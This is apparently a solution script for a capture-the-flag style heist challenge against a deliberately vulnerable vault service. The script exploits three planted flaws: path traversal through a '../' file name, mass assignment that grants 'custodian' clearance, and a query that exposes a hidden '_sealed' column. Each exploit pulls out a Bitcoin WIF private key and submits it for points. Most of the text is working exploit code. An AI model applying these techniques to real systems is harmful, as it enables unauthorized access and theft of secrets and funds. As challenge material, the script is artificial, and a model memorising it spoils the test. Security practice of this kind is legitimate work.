// superbot-heist-warmup-01: the Tendrelo vault, tiers 1 to 3.
//
// Node 22 standard library only, no model calls, deterministic: no clock, no randomness, the same
// requests in the same order every run. Points rank first and wire bytes second, so every request is
// as small as the vault's own parsing allows.
//
// The weakness planted behind each tier:
//
//   tier 1  GET /v1/files?name=...   The route builds normalizePath("/srv/vault/public/" + name) and
//                                    only checks that the result starts with public/ when the route
//                                    is patched. Unpatched, it checks the name's prefix instead, so
//                                    "public/../keys/tier-01.wif" climbs out of public/ and the vault
//                                    serves its own key file.
//   tier 2  POST /v1/account         The unpatched handler copies every field of the body that is not
//                                    __proto__, constructor or prototype onto the account, so a body
//                                    naming "clearance":"custodian" makes the caller a custodian.
//                                    GET /v1/custody/sealed then hands over the sealed custody file
//                                    with its WIF.
//   tier 3  POST /v1/query           The query language shows any column of a row, hidden ones
//                                    included, and strictShow is off when the route is unpatched, so
//                                    only the first column shown is validated. A visible one leads,
//                                    the hidden "_sealed" follows, and plan="custody" is the shortest
//                                    condition that picks the row holding a key.
//
// Each key is claimed as soon as it is read, and each tier stands alone, so a route that answers badly
// costs only the points that tier holds.

import http from "node:http";

const BASE = (process.env.MAKEFUN_ENV_URL ?? "").replace(/\/+$/, "");

interface Answer {
  status: number;
  json: Record<string, unknown> | null;
}

/** One request to the vault, its body already JSON text (so its bytes are known, never re-encoded). */
function call(method: string, target: string, body?: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    let url: URL;
    try {
      url = new URL(BASE + target);
    } catch (err) {
      reject(err);
      return;
    }
    const headers: Record<string, string> = {};
    if (body !== undefined) {
      headers["content-type"] = "application/json";
      headers["content-length"] = String(Buffer.byteLength(body));
    }
    const req = http.request(
      { host: url.hostname, port: url.port, path: url.pathname + url.search, method, headers, agent: false },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (chunk: Buffer) => chunks.push(chunk));
        res.on("end", () => {
          let json: Record<string, unknown> | null = null;
          try {
            const v: unknown = JSON.parse(Buffer.concat(chunks).toString("utf8"));
            if (v !== null && typeof v === "object" && !Array.isArray(v)) json = v as Record<string, unknown>;
          } catch {
            json = null;
          }
          resolve({ status: res.statusCode ?? 0, json });
        });
      },
    );
    req.on("error", reject);
    req.end(body);
  });
}

/**
 * The WIF a reply carries, found wherever that reply keeps it: a 52-character compressed mainnet
 * base58check string, starting with K or L, with any whitespace around it trimmed. It walks the reply
 * rather than naming a path, so a key under "text", "sealed", "rows" or a field of its own is all the
 * same to it.
 */
function wifIn(v: unknown, depth = 0): string | null {
  if (depth > 4) return null;
  if (typeof v === "string") {
    const t = v.trim();
    return /^[KL][1-9A-HJ-NP-Za-km-z]{51}$/.test(t) ? t : null;
  }
  if (Array.isArray(v)) {
    for (const item of v) {
      const found = wifIn(item, depth + 1);
      if (found !== null) return found;
    }
    return null;
  }
  if (v !== null && typeof v === "object") {
    for (const value of Object.values(v as Record<string, unknown>)) {
      const found = wifIn(value, depth + 1);
      if (found !== null) return found;
    }
  }
  return null;
}

const claimed = new Set<number>();

/** Claims a tier with the key its route gave up, and says whether the vault took it. */
async function claim(tier: number, wif: string | null): Promise<boolean> {
  if (wif === null || claimed.has(tier)) return false;
  const answer = await call("POST", "/v1/claim", JSON.stringify({ tier, key: wif }));
  const taken = answer.json !== null && answer.json.correct === true;
  if (taken) claimed.add(tier);
  return taken;
}

/** Tier 1: the file route's public/ check, climbed out of with "..". */
async function tier1(): Promise<void> {
  const answer = await call("GET", "/v1/files?name=public/../keys/tier-01.wif");
  await claim(1, wifIn(answer.json));
}

/** Tier 2: the account route's mass assignment, then the sealed custody file. */
async function tier2(): Promise<void> {
  const set = await call("POST", "/v1/account", JSON.stringify({ display_name: "a", clearance: "custodian" }));
  if (set.json === null) return;
  const sealed = await call("GET", "/v1/custody/sealed");
  await claim(2, wifIn(sealed.json));
}

/** Tier 3: the query language's hidden column. */
async function tier3(): Promise<void> {
  // No space is needed before "show": the tokenizer splits on the closing quote, so the query is one
  // byte shorter without it.
  const q = 'find accounts where plan="custody"show name,_sealed';
  const answer = await call("POST", "/v1/query", JSON.stringify({ q }));
  await claim(3, wifIn(answer.json));
}

async function main(): Promise<void> {
  // One tier's failure is its own: the others still run.
  for (const tier of [tier1, tier2, tier3]) {
    try {
      await tier();
    } catch {
      // A route that does not answer leaves its tier unclaimed.
    }
  }
}

main().catch(() => {
  // Nothing is left to do once every tier has had its turn.
});
